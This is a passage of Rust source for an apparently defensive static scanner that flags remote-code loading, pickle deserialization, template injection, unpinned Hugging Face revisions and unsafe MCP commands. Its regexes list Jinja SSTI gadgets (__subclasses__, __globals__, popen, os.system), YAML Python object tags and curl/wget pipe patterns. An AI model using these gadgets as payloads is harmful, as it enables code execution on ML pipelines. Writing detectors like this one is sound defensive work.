//! Offline static security rules for AI/ML dataset & model pipelines and
//! MCP / agent configurations.
//!
//! Directly targets the intrusion classes observed in autonomous-agent and
//! Hugging Face supply-chain compromises:
//!
//! - `ai-pipeline.trust-remote-code` (`CWE-94`): `trust_remote_code=True` in
//!   Hugging Face dataset/model loaders.
//! - `ai-pipeline.unsafe-model-deser` (`CWE-502`): `torch.load(...)` without
//!   `weights_only=True`, plus `joblib.load`, `dill.load(s)`, and
//!   `cloudpickle.load(s)`.
//! - `ai-pipeline.dataset-template-injection` (`CWE-1336`): YAML Python object
//!   tags and Jinja2 SSTI code-execution gadgets in model/dataset configs and
//!   `README.md` YAML frontmatter.
//! - `ai-pipeline.unpinned-hf-revision` (`CWE-829`): two-segment Hugging Face
//!   Hub repo IDs loaded without a 40-character commit SHA `revision=`.
//! - `ai-pipeline.mcp-unsafe-exec` (`CWE-78`): MCP server entries invoking raw
//!   shells, unpinned `npx -y` packages, or `curl`/`wget` piped commands.
//!
//! Pure, deterministic, and zero-network.

use std::collections::BTreeSet;
use std::path::Path;
use std::sync::LazyLock;

use regex::Regex;
use serde_json::Value;

use crate::model::{Category, Finding, Location, Severity};

pub const SCANNER: &str = "ai-models";

const RULE_TRUST_REMOTE_CODE: &str = "ai-pipeline.trust-remote-code";
const RULE_UNSAFE_MODEL_DESER: &str = "ai-pipeline.unsafe-model-deser";
const RULE_DATASET_TEMPLATE_INJECTION: &str = "ai-pipeline.dataset-template-injection";
const RULE_UNPINNED_HF_REVISION: &str = "ai-pipeline.unpinned-hf-revision";
const RULE_MCP_UNSAFE_EXEC: &str = "ai-pipeline.mcp-unsafe-exec";

// ------------------------------------------------------------------ regexes --

static HF_TRUST_CALL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?x)
        (?:
            \b(?:Auto(?:Model\w*|Tokenizer|Config|Processor|FeatureExtractor|ImageProcessor|Backbone)
                |DiffusionPipeline|StableDiffusion\w*)\s*\.\s*from_(?:pretrained|config)
            |\bfrom_pretrained
            |\bload_dataset(?:_builder)?
            |\bAuto(?:Model\w*|Tokenizer|Config|Processor|FeatureExtractor|ImageProcessor|Backbone)
            |\bpipeline
            |\bSentenceTransformer
            |\bCrossEncoder
            |\bevaluate\s*\.\s*load
            |\b(?:vllm\s*\.\s*)?LLM
        )\s*\(",
    )
    .expect("valid hf trust call regex")
});

static TRUST_REMOTE_TRUE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\btrust_remote_code\s*=\s*True\b").expect("valid trust_remote_code regex")
});

static TORCH_LOAD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?:^|[^.\w])torch(?:\.serialization)?\.load\s*\(").expect("valid torch.load regex")
});

static WEIGHTS_ONLY_TRUE_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\bweights_only\s*=\s*True\b").expect("valid weights_only regex"));

static UNSAFE_PICKLE_LOAD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?:^|[^.\w])(joblib\.load|(?:dill|cloudpickle)\.loads?)\s*\(")
        .expect("valid unsafe pickle loader regex")
});

static HF_PIN_CALL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?x)
        (?:
            \b(?:Auto(?:Model\w*|Tokenizer|Config|Processor|FeatureExtractor|ImageProcessor|Backbone)
                |DiffusionPipeline|StableDiffusion\w*)\s*\.\s*from_pretrained
            |\bfrom_pretrained
            |\bload_dataset(?:_builder)?
            |\bhf_hub_download
            |\bsnapshot_download
        )\s*\(",
    )
    .expect("valid hf pin call regex")
});

static REPO_ID_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^[A-Za-z0-9][A-Za-z0-9_.-]{0,95}/[A-Za-z0-9][A-Za-z0-9_.-]{0,95}$")
        .expect("valid hf repo id regex")
});

static REVISION_LITERAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"\b(?:revision|commit_hash)\s*=\s*["']([^"'\n]{0,128})["']"#)
        .expect("valid revision literal regex")
});

static REVISION_NONE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\b(?:revision|commit_hash)\s*=\s*None\b").expect("valid revision None regex")
});

static REVISION_ANY_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\b(?:revision|commit_hash)\s*=").expect("valid revision regex"));

static COMMIT_SHA_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^[0-9a-fA-F]{40}$").expect("valid commit sha regex"));

static YAML_PYTHON_TAG_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)!!python/(?:object(?:/(?:apply|new))?|name|module)\b")
        .expect("valid yaml python tag regex")
});

static SSTI_EXPR_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?x)
        (?:
            \{\{(?:[^}\n]|\}[^}\n])*?(?:__class__|__subclasses__|__import__|__builtins__|__globals__|__mro__|(?i:\bpopen\b)|\bos\.system\b|\bsubprocess\.)
            |\{%(?:[^%\n]|%[^}\n])*?(?:__class__|__subclasses__|__import__|__builtins__|__globals__|__mro__|(?i:\bpopen\b)|\bos\.system\b|\bsubprocess\.)
            |\bcycler\.__init__\.__globals__\b
            |\blipsum\.__globals__\b
            |\b(?:joiner|namespace)\.__init__\.__globals__\b
        )",
    )
    .expect("valid ssti expr regex")
});

static CURL_WGET_PIPE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(?:curl|wget)\b[^|\n]*\|").expect("valid curl/wget pipe regex")
});

// --------------------------------------------------------------- public api --

/// Scans one file's text for AI/ML pipeline and MCP/agent security issues.
///
/// Pure, deterministic, and offline. Supports inline `reddog:ignore` (or
/// `reddog:ignore[<rule-id>]`) suppression comments.
pub fn scan_text(rel_path: &str, content: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let lower_name = file_name_lower(rel_path);
    let ext = extension_lower(rel_path);

    match ext.as_str() {
        "py" | "pyw" => {
            scan_python(rel_path, content, true, &mut findings);
        }
        "ipynb" => {
            scan_ipynb(rel_path, content, &mut findings);
        }
        "yaml" | "yml" | "toml" => {
            scan_template_lines(rel_path, content, false, &mut findings);
        }
        "json" => {
            scan_template_lines(rel_path, content, true, &mut findings);
            if is_mcp_config_file(rel_path, &lower_name, content) {
                scan_mcp_json(rel_path, content, &mut findings);
            }
        }
        "md" if lower_name == "readme.md" => {
            scan_readme_frontmatter(rel_path, content, &mut findings);
        }
        _ => {}
    }

    // Deduplicate identical findings on the same line while preserving
    // deterministic line + rule ordering.
    findings.sort_by(|a, b| {
        let la = finding_line(a);
        let lb = finding_line(b);
        la.cmp(&lb)
            .then_with(|| a.rule_id.cmp(&b.rule_id))
            .then_with(|| a.fingerprint.cmp(&b.fingerprint))
    });
    let mut seen = BTreeSet::new();
    findings.retain(|f| seen.insert((finding_line(f), f.rule_id.clone(), f.fingerprint.clone())));
    findings
}

fn finding_line(f: &Finding) -> u32 {
    match f.location {
        Location::File { line, .. } => line.unwrap_or(0),
        _ => 0,
    }
}

fn file_name_lower(path: &str) -> String {
    Path::new(path)
        .file_name()
        .and_then(|n| n.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default()
}

fn extension_lower(path: &str) -> String {
    Path::new(path)
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default()
}

// -------------------------------------------------------------- suppression --

/// Returns `true` if `line` contains `reddog:ignore` covering `rule_id`.
///
/// Accepts both blanket `reddog:ignore` and rule-scoped
/// `reddog:ignore[rule.a, rule.b]`.
fn line_suppresses_rule(line: &str, rule_id: &str) -> bool {
    let mut rest = line;
    while let Some(pos) = rest.find("reddog:ignore") {
        let after = &rest[pos + "reddog:ignore".len()..];
        if let Some(bracketed) = after.strip_prefix('[')
            && let Some(end) = bracketed.find(']')
        {
            let list = &bracketed[..end];
            if list.split(',').any(|r| r.trim() == rule_id) {
                return true;
            }
            rest = &bracketed[end + 1..];
            continue;
        }
        return true;
    }
    false
}

/// Checks `reddog:ignore` on every line in `start_line..=end_line` (1-based) as
/// well as an immediately preceding comment-only line (`#` or `//`).
fn is_span_suppressed(lines: &[&str], start_line: u32, end_line: u32, rule_id: &str) -> bool {
    if lines.is_empty() || start_line == 0 {
        return false;
    }
    let start_idx = (start_line as usize).saturating_sub(1);
    let end_idx = (end_line as usize)
        .saturating_sub(1)
        .min(lines.len().saturating_sub(1));
    if start_idx > end_idx {
        return false;
    }
    for line in &lines[start_idx..=end_idx] {
        if line_suppresses_rule(line, rule_id) {
            return true;
        }
    }
    if start_idx > 0 {
        let prev = lines[start_idx - 1].trim_start();
        if (prev.starts_with('#') || prev.starts_with("//")) && line_suppresses_rule(prev, rule_id)
        {
            return true;
        }
    }
    false
}

fn line_number_at(text: &str, byte_offset: usize) -> u32 {
    let clamped = byte_offset.min(text.len());
    text[..clamped].bytes().filter(|&b| b == b'\n').count() as u32 + 1
}

// ------------------------------------------------------------------- python --

/// Replaces Python `#` comments (outside strings) and standalone triple-quoted
/// docstrings with ASCII spaces while preserving every `\n` at the exact same
/// byte offset so line numbers and regex offsets match the original text.
fn mask_python_comments_and_docstrings(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut i = 0usize;
    let mut only_ws_on_line = true;
    let mut in_str: Option<u8> = None;
    // (quote_byte, is_docstring)
    let mut in_triple: Option<(u8, bool)> = None;

    let push_masked_char = |out: &mut String, ch: char| {
        if ch == '\n' {
            out.push('\n');
        } else {
            for _ in 0..ch.len_utf8() {
                out.push(' ');
            }
        }
    };

    while i < bytes.len() {
        let b = bytes[i];

        if let Some((q, is_doc)) = in_triple {
            if b == b'\\' && i + 1 < bytes.len() {
                let c1 = text[i..].chars().next().unwrap_or('\\');
                let next_i = i + c1.len_utf8();
                let c2 = text[next_i..].chars().next().unwrap_or(' ');
                if is_doc {
                    push_masked_char(&mut out, c1);
                    push_masked_char(&mut out, c2);
                } else {
                    out.push(c1);
                    out.push(c2);
                }
                i = next_i + c2.len_utf8();
                continue;
            }
            if b == q && i + 2 < bytes.len() && bytes[i + 1] == q && bytes[i + 2] == q {
                if is_doc {
                    out.push_str("   ");
                } else {
                    let qc = q as char;
                    out.push(qc);
                    out.push(qc);
                    out.push(qc);
                }
                i += 3;
                in_triple = None;
                continue;
            }
            let ch = text[i..].chars().next().unwrap_or(' ');
            if is_doc {
                push_masked_char(&mut out, ch);
            } else {
                out.push(ch);
            }
            if ch == '\n' {
                only_ws_on_line = true;
            }
            i += ch.len_utf8();
            continue;
        }

        if let Some(q) = in_str {
            if b == b'\\' && i + 1 < bytes.len() {
                let c1 = text[i..].chars().next().unwrap_or('\\');
                let next_i = i + c1.len_utf8();
                let c2 = text[next_i..].chars().next().unwrap_or(' ');
                out.push(c1);
                out.push(c2);
                i = next_i + c2.len_utf8();
                continue;
            }
            let ch = text[i..].chars().next().unwrap_or(' ');
            out.push(ch);
            if b == q {
                in_str = None;
            } else if b == b'\n' {
                in_str = None;
                only_ws_on_line = true;
            }
            i += ch.len_utf8();
            continue;
        }

        // Check for optional Python string prefix (`r`, `u`, `f`, `b`, `rb`, ...) before triple quote.
        if only_ws_on_line && matches!(b, b'r' | b'R' | b'u' | b'U' | b'f' | b'F' | b'b' | b'B') {
            let mut j = i + 1;
            if j < bytes.len() && matches!(bytes[j], b'r' | b'R' | b'f' | b'F' | b'b' | b'B') {
                j += 1;
            }
            if j + 2 < bytes.len()
                && matches!(bytes[j], b'"' | b'\'')
                && bytes[j + 1] == bytes[j]
                && bytes[j + 2] == bytes[j]
            {
                let q = bytes[j];
                for _ in i..j + 3 {
                    out.push(' ');
                }
                i = j + 3;
                in_triple = Some((q, true));
                only_ws_on_line = false;
                continue;
            }
        }

        if matches!(b, b'"' | b'\'') {
            if i + 2 < bytes.len() && bytes[i + 1] == b && bytes[i + 2] == b {
                let is_doc = only_ws_on_line;
                if is_doc {
                    out.push_str("   ");
                } else {
                    let qc = b as char;
                    out.push(qc);
                    out.push(qc);
                    out.push(qc);
                }
                i += 3;
                in_triple = Some((b, is_doc));
                only_ws_on_line = false;
                continue;
            }
            out.push(b as char);
            in_str = Some(b);
            only_ws_on_line = false;
            i += 1;
            continue;
        }

        if b == b'#' {
            while i < bytes.len() && bytes[i] != b'\n' {
                let ch = text[i..].chars().next().unwrap_or(' ');
                push_masked_char(&mut out, ch);
                i += ch.len_utf8();
            }
            continue;
        }

        let ch = text[i..].chars().next().unwrap_or(' ');
        out.push(ch);
        if ch == '\n' {
            only_ws_on_line = true;
        } else if !ch.is_whitespace() {
            only_ws_on_line = false;
        }
        i += ch.len_utf8();
    }

    out
}

/// Extracts balanced parenthesized arguments starting at `open_paren` (the byte
/// index of `(`), respecting Python string literals. Returns `(args_slice, end_byte)`.
fn python_call_args(text: &str, open_paren: usize) -> (&str, usize) {
    let bytes = text.as_bytes();
    let mut depth = 0i32;
    let mut in_str: Option<u8> = None;
    let mut i = open_paren;
    let limit = (open_paren + 4096).min(bytes.len());

    while i < limit {
        let b = bytes[i];
        if let Some(q) = in_str {
            if b == b'\\' {
                i += 2;
                continue;
            }
            if b == q {
                in_str = None;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' | b'\'' => {
                in_str = Some(b);
            }
            b'(' => depth += 1,
            b')' => {
                depth -= 1;
                if depth == 0 {
                    return (&text[open_paren + 1..i], i);
                }
            }
            _ => {}
        }
        i += 1;
    }

    // Clamp to valid UTF-8 boundary when unmatched.
    let mut end = limit;
    while end > open_paren + 1 && !text.is_char_boundary(end) {
        end -= 1;
    }
    (&text[open_paren + 1..end], end)
}

/// Splits top-level comma-separated Python call arguments, respecting strings
/// and nested `()`, `[]`, `{}`.
fn split_python_args(args: &str) -> Vec<&str> {
    let bytes = args.as_bytes();
    let mut out = Vec::new();
    let mut start = 0usize;
    let mut depth = 0usize;
    let mut in_str: Option<u8> = None;
    let mut i = 0usize;

    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = in_str {
            if b == b'\\' {
                i += 2;
                continue;
            }
            if b == q {
                in_str = None;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' | b'\'' => in_str = Some(b),
            b'(' | b'[' | b'{' => depth += 1,
            b')' | b']' | b'}' => depth = depth.saturating_sub(1),
            b',' if depth == 0 => {
                out.push(args[start..i].trim());
                start = i + 1;
            }
            _ => {}
        }
        i += 1;
    }
    if start <= args.len() {
        let tail = args[start..].trim();
        if !tail.is_empty() {
            out.push(tail);
        }
    }
    out
}

/// Unwraps a simple single- or double-quoted Python string literal.
fn unquote_python_literal(expr: &str) -> Option<&str> {
    let trimmed = expr.trim();
    let trimmed = trimmed
        .strip_prefix('r')
        .or_else(|| trimmed.strip_prefix('R'))
        .or_else(|| trimmed.strip_prefix('u'))
        .unwrap_or(trimmed);
    if trimmed.len() < 2 {
        return None;
    }
    let bytes = trimmed.as_bytes();
    let q = bytes[0];
    if !matches!(q, b'"' | b'\'') || bytes[trimmed.len() - 1] != q {
        return None;
    }
    let inner = &trimmed[1..trimmed.len() - 1];
    // Reject concatenated expressions like `"a" + "b"`.
    if inner.contains(q as char) && !inner.contains(&format!("\\{}", q as char)) {
        return None;
    }
    Some(inner)
}

fn has_local_file_extension(repo: &str) -> bool {
    let lower = repo.to_ascii_lowercase();
    const LOCAL_EXTS: &[&str] = &[
        ".pt",
        ".pth",
        ".bin",
        ".ckpt",
        ".pkl",
        ".pickle",
        ".joblib",
        ".safetensors",
        ".onnx",
        ".gguf",
        ".json",
        ".jsonl",
        ".yaml",
        ".yml",
        ".toml",
        ".csv",
        ".tsv",
        ".parquet",
        ".arrow",
        ".txt",
        ".py",
        ".tar",
        ".gz",
        ".zip",
    ];
    LOCAL_EXTS.iter().any(|ext| lower.ends_with(ext))
}

/// Extracts a two-segment Hugging Face Hub repo ID (`org/name`) from either the
/// first positional argument or a known repo keyword argument.
fn extract_hf_repo_arg(args: &str) -> Option<String> {
    const REPO_KEYS: &[&str] = &[
        "repo_id",
        "path",
        "pretrained_model_name_or_path",
        "model_name_or_path",
        "model",
    ];

    for (idx, part) in split_python_args(args).into_iter().enumerate() {
        let candidate = if let Some((k, v)) = part.split_once('=') {
            let key = k.trim();
            if !REPO_KEYS.contains(&key) {
                continue;
            }
            unquote_python_literal(v)
        } else if idx == 0 {
            unquote_python_literal(part)
        } else {
            None
        };

        if let Some(val) = candidate
            && REPO_ID_RE.is_match(val)
            && !has_local_file_extension(val)
        {
            return Some(val.to_string());
        }
    }
    None
}

fn scan_python(rel_path: &str, content: &str, check_unpinned_hf: bool, out: &mut Vec<Finding>) {
    let orig_lines: Vec<&str> = content.lines().map(|l| l.trim_end_matches('\r')).collect();
    let masked = mask_python_comments_and_docstrings(content);

    // 1. ai-pipeline.trust-remote-code (CWE-94)
    for m in HF_TRUST_CALL_RE.find_iter(&masked) {
        let open_paren = m.end() - 1;
        let (args, end_byte) = python_call_args(&masked, open_paren);
        let Some(tm) = TRUST_REMOTE_TRUE_RE.find(args) else {
            continue;
        };
        let call_start_line = line_number_at(&masked, m.start());
        let call_end_line = line_number_at(&masked, end_byte);
        let trust_line = line_number_at(&masked, open_paren + 1 + tm.start());
        if is_span_suppressed(
            &orig_lines,
            call_start_line,
            call_end_line,
            RULE_TRUST_REMOTE_CODE,
        ) {
            continue;
        }
        let repo = extract_hf_repo_arg(args);
        let target_label = repo.as_deref().unwrap_or("remote Hugging Face repository");
        let fp_key = repo
            .as_deref()
            .unwrap_or_else(|| m.as_str().trim_end_matches('(').trim());
        out.push(
            Finding::new(
                SCANNER,
                RULE_TRUST_REMOTE_CODE,
                Category::CodeWeakness,
                Severity::High,
                format!("trust_remote_code=True enables arbitrary code execution ({target_label})"),
                Location::File {
                    path: rel_path.to_string(),
                    line: Some(trust_line),
                },
            )
            .fingerprint_with(fp_key)
            .description(format!(
                "Loading {target_label} with trust_remote_code=True downloads and executes \
                 arbitrary Python code from the remote repository during model or dataset \
                 initialization (CWE-94)."
            ))
            .remediation(
                "Remove trust_remote_code=True (or set trust_remote_code=False) and use built-in \
                 model/dataset loaders; if custom code is unavoidable, audit it and pin revision= \
                 to a full 40-character commit SHA.",
            )
            .references([
                "https://cwe.mitre.org/data/definitions/94.html",
                "https://huggingface.co/docs/hub/security",
            ]),
        );
    }

    // 2a. ai-pipeline.unsafe-model-deser (CWE-502): torch.load without weights_only=True
    for m in TORCH_LOAD_RE.find_iter(&masked) {
        let open_paren = m.end() - 1;
        let (args, end_byte) = python_call_args(&masked, open_paren);
        if WEIGHTS_ONLY_TRUE_RE.is_match(args) {
            continue;
        }
        let call_start_line = line_number_at(&masked, open_paren);
        let call_end_line = line_number_at(&masked, end_byte);
        if is_span_suppressed(
            &orig_lines,
            call_start_line,
            call_end_line,
            RULE_UNSAFE_MODEL_DESER,
        ) {
            continue;
        }
        let arg_hint = split_python_args(args)
            .first()
            .copied()
            .unwrap_or("torch.load");
        out.push(
            Finding::new(
                SCANNER,
                RULE_UNSAFE_MODEL_DESER,
                Category::CodeWeakness,
                Severity::High,
                "Unsafe torch.load() without weights_only=True",
                Location::File {
                    path: rel_path.to_string(),
                    line: Some(call_start_line),
                },
            )
            .fingerprint_with(&format!("torch.load:{arg_hint}"))
            .description(
                "torch.load() without weights_only=True uses Python pickle deserialization, \
                 allowing a malicious checkpoint or model file to execute arbitrary code on load \
                 (CWE-502).",
            )
            .remediation(
                "Pass weights_only=True to torch.load(...) or migrate model weights to the \
                 safetensors format.",
            )
            .references([
                "https://cwe.mitre.org/data/definitions/502.html",
                "https://pytorch.org/docs/stable/generated/torch.load.html",
            ]),
        );
    }

    // 2b. ai-pipeline.unsafe-model-deser (CWE-502): joblib.load / dill.load / cloudpickle.load
    for caps in UNSAFE_PICKLE_LOAD_RE.captures_iter(&masked) {
        let Some(full) = caps.get(0) else { continue };
        let Some(callee_m) = caps.get(1) else {
            continue;
        };
        let callee = callee_m.as_str();
        let open_paren = full.end() - 1;
        let (args, end_byte) = python_call_args(&masked, open_paren);
        let call_start_line = line_number_at(&masked, callee_m.start());
        let call_end_line = line_number_at(&masked, end_byte);
        if is_span_suppressed(
            &orig_lines,
            call_start_line,
            call_end_line,
            RULE_UNSAFE_MODEL_DESER,
        ) {
            continue;
        }
        let arg_hint = split_python_args(args).first().copied().unwrap_or(callee);
        out.push(
            Finding::new(
                SCANNER,
                RULE_UNSAFE_MODEL_DESER,
                Category::CodeWeakness,
                Severity::High,
                format!("Unsafe pickle-based model deserialization via {callee}()"),
                Location::File {
                    path: rel_path.to_string(),
                    line: Some(call_start_line),
                },
            )
            .fingerprint_with(&format!("{callee}:{arg_hint}"))
            .description(format!(
                "{callee}() deserializes arbitrary Python objects via pickle opcodes, enabling \
                 arbitrary code execution when loading untrusted model artifacts (CWE-502)."
            ))
            .remediation(
                "Avoid loading untrusted pickle/joblib/dill/cloudpickle artifacts; serialize model \
                 weights with safetensors, ONNX, or skops.io with explicit trusted types.",
            )
            .references(["https://cwe.mitre.org/data/definitions/502.html"]),
        );
    }

    // 4. ai-pipeline.unpinned-hf-revision (CWE-829)
    if check_unpinned_hf {
        for m in HF_PIN_CALL_RE.find_iter(&masked) {
            let open_paren = m.end() - 1;
            let (args, end_byte) = python_call_args(&masked, open_paren);
            let Some(repo) = extract_hf_repo_arg(args) else {
                continue;
            };

            let unpinned_reason: Option<String> =
                if let Some(caps) = REVISION_LITERAL_RE.captures(args) {
                    let rev = caps.get(1).map(|c| c.as_str()).unwrap_or("");
                    if COMMIT_SHA_RE.is_match(rev) {
                        None
                    } else {
                        Some(format!(
                            "mutable ref \"{rev}\" instead of a 40-char commit SHA"
                        ))
                    }
                } else if REVISION_NONE_RE.is_match(args) {
                    Some("revision=None instead of a 40-char commit SHA".to_string())
                } else if REVISION_ANY_RE.is_match(args) {
                    // Dynamic variable (e.g. revision=MODEL_COMMIT): avoid false positives.
                    None
                } else {
                    Some("no revision= argument".to_string())
                };

            let Some(reason) = unpinned_reason else {
                continue;
            };

            let call_start_line = line_number_at(&masked, m.start());
            let call_end_line = line_number_at(&masked, end_byte);
            if is_span_suppressed(
                &orig_lines,
                call_start_line,
                call_end_line,
                RULE_UNPINNED_HF_REVISION,
            ) {
                continue;
            }

            out.push(
                Finding::new(
                    SCANNER,
                    RULE_UNPINNED_HF_REVISION,
                    Category::CodeWeakness,
                    Severity::Medium,
                    format!("Unpinned Hugging Face Hub reference: {repo}"),
                    Location::File {
                        path: rel_path.to_string(),
                        line: Some(call_start_line),
                    },
                )
                .fingerprint_with(&repo)
                .description(format!(
                    "Hugging Face Hub asset \"{repo}\" is loaded with {reason}; upstream changes \
                     or repository takeover can silently swap weights, templates, or dataset code \
                     (CWE-829)."
                ))
                .remediation(
                    "Pin revision=\"<40-character commit SHA>\" on every from_pretrained(), \
                     load_dataset(), and Hugging Face Hub download call.",
                )
                .references([
                    "https://cwe.mitre.org/data/definitions/829.html",
                    "https://huggingface.co/docs/hub/security",
                ]),
            );
        }
    }
}

/// Scans a Jupyter `.ipynb` file (either real nbformat JSON or plain Python
/// fallback) for `trust-remote-code` and `unsafe-model-deser`.
fn scan_ipynb(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(val) = serde_json::from_str::<Value>(content) else {
        scan_python(rel_path, content, false, out);
        return;
    };
    let Some(cells) = val.get("cells").and_then(Value::as_array) else {
        scan_python(rel_path, content, false, out);
        return;
    };

    let mut search_cursor = 0usize;
    for cell in cells {
        if cell.get("cell_type").and_then(Value::as_str) != Some("code") {
            continue;
        }
        let cell_code = match cell.get("source") {
            Some(Value::String(s)) => s.clone(),
            Some(Value::Array(arr)) => arr
                .iter()
                .filter_map(Value::as_str)
                .collect::<Vec<_>>()
                .concat(),
            _ => continue,
        };
        if cell_code.is_empty() {
            continue;
        }

        let cell_lines: Vec<&str> = cell_code
            .lines()
            .map(|l| l.trim_end_matches('\r'))
            .collect();
        let mut cell_findings = Vec::new();
        scan_python(rel_path, &cell_code, false, &mut cell_findings);

        for mut f in cell_findings {
            let mapped_line = if let Location::File { line: Some(l), .. } = f.location {
                let raw_cell_line = cell_lines
                    .get((l as usize).saturating_sub(1))
                    .copied()
                    .unwrap_or("");
                locate_json_string_line(content, raw_cell_line, &mut search_cursor).unwrap_or(l)
            } else {
                1
            };
            f.location = Location::File {
                path: rel_path.to_string(),
                line: Some(mapped_line),
            };
            out.push(f);
        }
    }
}

fn locate_json_string_line(raw: &str, cell_line: &str, cursor: &mut usize) -> Option<u32> {
    if cell_line.is_empty() {
        return None;
    }
    let encoded = serde_json::to_string(cell_line).ok()?;
    let prefix = encoded.strip_suffix('"').unwrap_or(&encoded);
    if let Some(rel) = raw[*cursor..].find(prefix) {
        let abs = *cursor + rel;
        *cursor = abs + prefix.len();
        return Some(line_number_at(raw, abs));
    }
    if let Some(abs) = raw.find(prefix) {
        return Some(line_number_at(raw, abs));
    }
    None
}

// ----------------------------------------------- dataset template injection --

fn scan_readme_frontmatter(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let lines: Vec<&str> = content.lines().map(|l| l.trim_end_matches('\r')).collect();
    let Some(first) = lines.first() else {
        return;
    };
    if first.trim_start_matches('\u{feff}').trim() != "---" {
        return;
    }
    let Some(close_idx) = lines
        .iter()
        .enumerate()
        .skip(1)
        .find_map(|(i, l)| matches!(l.trim(), "---" | "...").then_some(i))
    else {
        return;
    };
    scan_template_slice(rel_path, &lines, 1, close_idx, false, out);
}

fn scan_template_lines(rel_path: &str, content: &str, is_json: bool, out: &mut Vec<Finding>) {
    let lines: Vec<&str> = content.lines().map(|l| l.trim_end_matches('\r')).collect();
    scan_template_slice(rel_path, &lines, 0, lines.len(), is_json, out);
}

fn scan_template_slice(
    rel_path: &str,
    all_lines: &[&str],
    start_idx: usize,
    end_idx: usize,
    is_json: bool,
    out: &mut Vec<Finding>,
) {
    let mut flagged_lines = BTreeSet::new();

    for idx in start_idx..end_idx.min(all_lines.len()) {
        let line = all_lines[idx];
        let trimmed = line.trim_start();
        if trimmed.is_empty() {
            continue;
        }
        if !is_json && trimmed.starts_with('#') {
            continue;
        }
        if is_json && trimmed.starts_with("//") {
            continue;
        }
        let line_num = idx as u32 + 1;
        if is_span_suppressed(
            all_lines,
            line_num,
            line_num,
            RULE_DATASET_TEMPLATE_INJECTION,
        ) {
            continue;
        }

        if let Some(m) = YAML_PYTHON_TAG_RE.find(line) {
            flagged_lines.insert(line_num);
            emit_template_finding(
                rel_path,
                line_num,
                m.as_str(),
                "YAML Python object deserialization tag in AI/dataset configuration",
                out,
            );
            continue;
        }

        if let Some(m) = SSTI_EXPR_RE.find(line) {
            flagged_lines.insert(line_num);
            emit_template_finding(
                rel_path,
                line_num,
                &truncate_key(m.as_str(), 80),
                "Template injection / code-execution gadget in AI/dataset configuration",
                out,
            );
            continue;
        }

        // Handle multiline Jinja `{{ ... }}` or `{% ... %}` expressions in YAML/TOML.
        if !is_json
            && (line.contains("{{") || line.contains("{%"))
            && !line.contains("}}")
            && !line.contains("%}")
        {
            let mut joined = line.to_string();
            let win_end = (idx + 8).min(end_idx).min(all_lines.len());
            let mut last_line = line_num;
            for (offset, next) in all_lines[idx + 1..win_end].iter().enumerate() {
                joined.push(' ');
                joined.push_str(next.trim());
                last_line = (idx + 1 + offset) as u32 + 1;
                if next.contains("}}") || next.contains("%}") {
                    break;
                }
            }
            if !is_span_suppressed(
                all_lines,
                line_num,
                last_line,
                RULE_DATASET_TEMPLATE_INJECTION,
            ) && let Some(m) = SSTI_EXPR_RE.find(&joined)
                && flagged_lines.insert(line_num)
            {
                emit_template_finding(
                    rel_path,
                    line_num,
                    &truncate_key(m.as_str(), 80),
                    "Template injection / code-execution gadget in AI/dataset configuration",
                    out,
                );
            }
        }
    }
}

fn emit_template_finding(
    rel_path: &str,
    line_num: u32,
    indicator: &str,
    title: &str,
    out: &mut Vec<Finding>,
) {
    out.push(
        Finding::new(
            SCANNER,
            RULE_DATASET_TEMPLATE_INJECTION,
            Category::CodeWeakness,
            Severity::High,
            title,
            Location::File {
                path: rel_path.to_string(),
                line: Some(line_num),
            },
        )
        .fingerprint_with(indicator)
        .description(format!(
            "Detected potential template injection or unsafe deserialization payload \
             (\"{indicator}\") in AI model/dataset configuration; evaluating untrusted \
             chat_template expressions or YAML tags can lead to arbitrary code execution \
             (CWE-1336)."
        ))
        .remediation(
            "Remove Python YAML object tags (use yaml.safe_load) and restrict Jinja chat_template \
             rendering to a sandboxed environment without dunder attribute or OS command gadgets.",
        )
        .references(["https://cwe.mitre.org/data/definitions/1336.html"]),
    );
}

fn truncate_key(s: &str, max_chars: usize) -> String {
    s.chars().take(max_chars).collect()
}

// ---------------------------------------------------------- mcp unsafe exec --

fn is_mcp_config_file(rel_path: &str, lower_name: &str, content: &str) -> bool {
    if matches!(
        lower_name,
        "mcp.json"
            | ".mcp.json"
            | "mcp_servers.json"
            | "mcp-servers.json"
            | "mcp_config.json"
            | "mcp-config.json"
            | "claude_desktop_config.json"
            | "claude_code_config.json"
            | ".claude.json"
            | "cline_mcp_settings.json"
    ) {
        return true;
    }
    if lower_name.contains("mcp") && lower_name.ends_with(".json") {
        return true;
    }
    let norm = rel_path.replace('\\', "/").to_ascii_lowercase();
    if (norm.contains("/.cursor/") || norm.contains("/.vscode/") || norm.contains("/.windsurf/"))
        && lower_name.contains("mcp")
    {
        return true;
    }
    content.contains("\"mcpServers\"") || content.contains("\"mcp_servers\"")
}

/// Strips JSONC `//` and `/* ... */` comments outside string literals while
/// preserving newlines so `serde_json` can parse configs containing inline
/// `// reddog:ignore` annotations.
fn strip_json_comments(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
